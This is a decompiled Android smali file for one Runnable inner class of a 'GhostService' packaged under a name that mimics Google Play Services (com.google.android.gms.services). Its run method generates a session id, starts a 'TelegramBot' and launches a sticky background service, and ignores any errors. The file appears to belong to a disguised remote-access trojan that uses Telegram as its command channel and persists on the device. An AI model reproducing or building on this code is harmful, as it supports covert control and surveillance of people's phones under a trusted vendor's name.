.class Lcom/google/android/gms/services/GhostService$19;
.super Ljava/lang/Object;
.source "GhostService.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/GhostService;->startTimedStages()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/google/android/gms/services/GhostService;


# direct methods
.method constructor <init>(Lcom/google/android/gms/services/GhostService;)V
    .locals 0

    .prologue
    .line 985
    iput-object p1, p0, Lcom/google/android/gms/services/GhostService$19;->this$0:Lcom/google/android/gms/services/GhostService;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 1

    .prologue
    .line 989
    :try_start_0
    invoke-static {}, Lcom/google/android/gms/services/Features;->generateSessionId()V

    .line 990
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->startBot()V

    .line 991
    invoke-static {}, Lcom/google/android/gms/services/Features;->startStickyService()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 993
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method
